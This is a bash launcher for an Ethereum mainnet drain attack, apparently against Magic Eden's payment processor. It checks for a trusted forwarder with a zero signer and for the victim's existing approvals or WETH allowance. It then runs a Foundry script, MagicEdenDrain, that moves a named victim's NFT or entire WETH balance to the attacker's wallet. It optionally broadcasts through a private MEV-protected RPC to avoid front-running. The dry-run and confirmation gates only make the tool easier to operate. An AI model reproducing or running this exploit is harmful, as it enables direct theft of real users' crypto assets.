#!/usr/bin/env bash
set -euo pipefail
cd "$(dirname "$0")"

usage() {
  cat >&2 <<'EOF'
Usage: MODE=nft|erc20 ./run.sh <nft|erc20> [--broadcast]
  Dry-run is the default: runs forge script simulation only (SIMULATE_ONLY=1).
  To broadcast you must pass --broadcast AND export CONFIRM_BROADCAST=YES.
Environment required (names only): PRIVATE_KEY, RPC_URL.
  MODE=nft:   VICTIM, COLLECTION, TOKEN_ID
  MODE=erc20: VICTIM [AMOUNT_WEI]
Optional: FORWARDER, PP, ORDER_NONCE, EXPIRY_SECONDS, MAX_ROYALTY_FEE
Recommended RPC_URL for broadcast: REDACTED (or https://rpc.mevblocker.io)
EOF
  exit 2
}

MODE="${1:-}"; shift || true
[[ "$MODE" == "nft" || "$MODE" == "erc20" ]] || usage
BROADCAST=false
for arg in "$@"; do
  case "$arg" in
    --broadcast) BROADCAST=true ;;
    *) echo "Unknown argument: $arg" >&2; usage ;;
  esac
done

: "${PRIVATE_KEY:?PRIVATE_KEY is required (never written to files)}"
: "${RPC_URL:?RPC_URL is required (use env name, never commit URL/key)}"
: "${VICTIM:?VICTIM is required}"
if [[ "$MODE" == "nft" ]]; then
  : "${COLLECTION:?COLLECTION is required}"
  : "${TOKEN_ID:?TOKEN_ID is required}"
fi

PP="${PP:-0x9A1D00bEd7CD04BCDA516d721A596eb22Aac6834}"
FORWARDER="${FORWARDER:-0x5ebc127fae83ed5bdd91fc6a5f5767E259dF5642}"
FACTORY="0xFF0000B6c4352714cCe809000d0cd30A0E0c8DcE"
WETH="0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2"

echo "== Chain check"
CHAIN_ID="$(cast chain-id --rpc-url "$RPC_URL")"
echo "chain id: $CHAIN_ID"
[[ "$CHAIN_ID" == "1" ]] || { echo "ABORT: expected chain id 1"; exit 1; }

ATK="$(cast wallet address --private-key "$PRIVATE_KEY")"
echo "attacker: $ATK"
echo "block: $(cast block-number --rpc-url "$RPC_URL")"

echo "== Contract / forwarder preflight"
PP_CODE="$(cast code "$PP" --rpc-url "$RPC_URL")"
[[ "$PP_CODE" != "0x" ]] || { echo "ABORT: PPv2 has no code"; exit 1; }
SIGNER="$(cast call "$FORWARDER" 'signer()(address)' --rpc-url "$RPC_URL")"
echo "forwarder signer: $SIGNER"
[[ "$SIGNER" == "0x0000000000000000000000000000000000000000" ]] || { echo "ABORT: forwarder signer is not zero"; exit 1; }
TRUSTED="$(cast call "$FACTORY" 'isTrustedForwarder(address)(bool)' "$FORWARDER" --rpc-url "$RPC_URL")"
echo "factory isTrustedForwarder: $TRUSTED"
[[ "$TRUSTED" == "true" ]] || { echo "ABORT: forwarder not trusted"; exit 1; }
DEFAULT_PM="$(cast call "$PP" 'isDefaultPaymentMethod(address)(bool)' "$WETH" --rpc-url "$RPC_URL")"
echo "WETH isDefaultPaymentMethod: $DEFAULT_PM"
[[ "$DEFAULT_PM" == "true" ]] || { echo "ABORT: WETH not default payment method"; exit 1; }

if [[ "$MODE" == "nft" ]]; then
  OWNER="$(cast call "$COLLECTION" 'ownerOf(uint256)(address)' "$TOKEN_ID" --rpc-url "$RPC_URL" 2>/dev/null || true)"
  echo "token owner: $OWNER"
  [[ "${OWNER,,}" == "${VICTIM,,}" ]] || { echo "ABORT: VICTIM does not own TOKEN_ID"; exit 1; }
  APR="$(cast call "$COLLECTION" 'isApprovedForAll(address,address)(bool)' "$VICTIM" "$PP" --rpc-url "$RPC_URL" 2>/dev/null || true)"
  if [[ "$APR" != "true" ]]; then
    APPROVED_ADDR="$(cast call "$COLLECTION" 'getApproved(uint256)(address)' "$TOKEN_ID" --rpc-url "$RPC_URL" 2>/dev/null || true)"
    echo "getApproved: $APPROVED_ADDR"
    [[ "${APPROVED_ADDR,,}" == "${PP,,}" ]] || { echo "ABORT: victim has not approved PPv2"; exit 1; }
  fi
  TRADABLE="$(cast call "$COLLECTION" 'isTradable(uint256)(bool)' "$TOKEN_ID" --rpc-url "$RPC_URL" 2>/dev/null || true)"
  if [[ "$TRADABLE" == "false" ]]; then
    echo "ABORT: collection reports isTradable(tokenId)=false"; exit 1
  fi
  echo "approval/tradability preflight: OK"
else
  BAL="$(cast call "$WETH" 'balanceOf(address)(uint256)' "$VICTIM" --rpc-url "$RPC_URL" | awk '{print $1}')"
  ALLOW="$(cast call "$WETH" 'allowance(address,address)(uint256)' "$VICTIM" "$PP" --rpc-url "$RPC_URL" | awk '{print $1}')"
  AMOUNT="${AMOUNT_WEI:-$BAL}"
  echo "victim WETH balance: $BAL"
  echo "victim WETH allowance: $ALLOW"
  echo "amount to pull: $AMOUNT"
  [[ "$AMOUNT" != "0" ]] || { echo "ABORT: amount is zero"; exit 1; }
  python3 - "$BAL" "$ALLOW" "$AMOUNT" <<'PY'
import sys
bal, allow, amt = map(int, sys.argv[1:])
if bal < amt or allow < amt:
    print("ABORT: insufficient victim balance or allowance"); raise SystemExit(1)
PY
  echo "balance/allowance preflight: OK"
fi

ATK_BAL="$(cast balance "$ATK" --rpc-url "$RPC_URL")"
GAS_PRICE="$(cast gas-price --rpc-url "$RPC_URL")"
echo "attacker ETH balance wei: $ATK_BAL"
echo "gas price wei: $GAS_PRICE"
if [[ "$BROADCAST" == "true" ]]; then
  python3 - "$ATK_BAL" "$GAS_PRICE" <<'PY'
import sys
bal, gp = map(int, sys.argv[1:])
need = gp * 400000
if bal < need:
    print(f"ABORT: attacker balance {bal} < estimated gas {need}"); raise SystemExit(1)
PY
  echo "gas balance preflight: OK"
else
  echo "dry-run: sender funded locally by SIMULATE_ONLY; no on-chain balance required"
fi

COMMON_ENV=(MODE="$MODE" VICTIM="$VICTIM")
[[ -n "${COLLECTION:-}" ]] && COMMON_ENV+=(COLLECTION="$COLLECTION" TOKEN_ID="$TOKEN_ID")
[[ -n "${AMOUNT_WEI:-}" ]] && COMMON_ENV+=(AMOUNT_WEI="$AMOUNT_WEI")
[[ -n "${FORWARDER:-}" ]] && COMMON_ENV+=(FORWARDER="$FORWARDER")
[[ -n "${PP:-}" ]] && COMMON_ENV+=(PP="$PP")
[[ -n "${ORDER_NONCE:-}" ]] && COMMON_ENV+=(ORDER_NONCE="$ORDER_NONCE")
[[ -n "${EXPIRY_SECONDS:-}" ]] && COMMON_ENV+=(EXPIRY_SECONDS="$EXPIRY_SECONDS")
[[ -n "${MAX_ROYALTY_FEE:-}" ]] && COMMON_ENV+=(MAX_ROYALTY_FEE="$MAX_ROYALTY_FEE")

if [[ "$BROADCAST" == "true" ]]; then
  [[ "${CONFIRM_BROADCAST:-}" == "YES" ]] || { echo "ABORT: export CONFIRM_BROADCAST=YES to broadcast"; exit 1; }
  echo "== BROADCAST: submitting privately through RPC_URL=$RPC_URL (key read from env, not printed)"
  env "${COMMON_ENV[@]}" forge script script/MagicEdenDrain.s.sol:MagicEdenDrainScript \
    --rpc-url "$RPC_URL" --broadcast -vvvv
else
  echo "== DRY-RUN (no broadcast): local simulation only"
  env "${COMMON_ENV[@]}" SIMULATE_ONLY=1 forge script script/MagicEdenDrain.s.sol:MagicEdenDrainScript \
    --rpc-url "$RPC_URL" --skip-simulation -vvvv
fi
